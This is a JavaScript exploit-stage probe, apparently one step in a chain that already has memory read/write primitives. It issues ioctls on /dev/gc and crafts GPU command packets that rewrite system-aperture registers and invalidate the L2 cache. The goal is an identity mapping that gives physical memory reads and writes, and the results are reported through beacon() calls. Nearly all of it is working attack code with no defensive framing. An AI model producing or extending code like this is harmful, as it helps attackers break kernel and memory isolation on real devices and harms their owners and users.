// probe437 — GC system-aperture identity bridge, corrected sequence.
//
// 0x2987=0x1d59 already has SYSTEM_ACCESS_MODE=3: inside
// [0x2985<<18, 0x2986<<18) vmid0 is physical=logical. Earlier probes used a
// 34-102 GB window (0x2986=0x22000/0x66000) and no L2/TLB invalidate, which
// killed the ring. This uses a narrow 256 KB window at PA 0x70000000 (outside
// the GC pool ~0x64d00000 and far below the ring VA), then GCVM_L2_CNTL2=3,
// then a TC/L2 read through the window. A real DRAM value (not the fault
// pattern) means vmid0 VA=PA and WRITE_DATA in that window is a physical write.
//
// Rounds: 0 open | 1 low | 2 high | 3 invalidate | 4 tc 0x70000000 |
//         5 read tc | 6 tc 0x6ff00000 (outside) | 7 read tc |
//         8 restore low | 9 restore high
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let wLow = -2, wHigh = -2, wInv = -2, rLow = -2, rHigh = -2, tcIn = 0, tcOut = 0;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyreg(reg) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, reg);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function copytc(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002); // src_sel=2 TC/L2
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function regwriteframe(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000); // NOP absorbs forced dw3
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700); // WRITE_DATA count=3
  write32(F + 0x08, 0x00100000); // dst_sel=0 register, WR_CONFIRM
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 10;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwriteframe(0x2985, 0x1C00); return [FR('wLow'), RD('fLow'), CL('cl1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { regwriteframe(0x2986, 0x1C01); return [FR('wHigh'), RD('fHigh'), CL('cl2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { regwriteframe(0x2841, 0x00000003); return [FR('wInv'), RD('fInv'), CL('cl3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) { copytc(0x70000000, 0); return [FR('tcIn'), CL('cl4'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 5) return [RD('rTcIn'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 6) { copytc(0x6ff00000, 0); return [FR('tcOut'), CL('cl6'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 7) return [RD('rTcOut'), { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 8) { regwriteframe(0x2985, 0x00000001); return [FR('rLow'), RD('fR1'), CL('cl8'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  regwriteframe(0x2986, 0x00000000);
  return [FR('rHigh'), RD('fR2'), CL('cl9'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = v[1] === null ? -1 : Number(BigInt.asIntN(64, v[1])); return false; }
  if (R === 1) { wLow = n(v[1]); return false; }
  if (R === 2) { wHigh = n(v[1]); return false; }
  if (R === 3) { wInv = n(v[1]); return false; }
  if (R === 5) { tcIn = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P437T1', `in=0x${tcIn.toString(16)}|low=${wLow}|high=${wHigh}|inv=${wInv}`); return false; }
  if (R === 7) { tcOut = Number((u64(ro) >> 8n) & 0xffffffffn); beacon('P437T2', `out=0x${tcOut.toString(16)}`); return false; }
  if (R === 8) { rLow = n(v[1]); return false; }
  if (R === 9) { rHigh = n(v[1]); return false; }
  return false;
}
function poc_finish() {
  beacon('P437', `low=${wLow},${rLow}|high=${wHigh},${rHigh}|inv=${wInv}|tcIn=0x${tcIn.toString(16)}|tcOut=0x${tcOut.toString(16)}`);
}
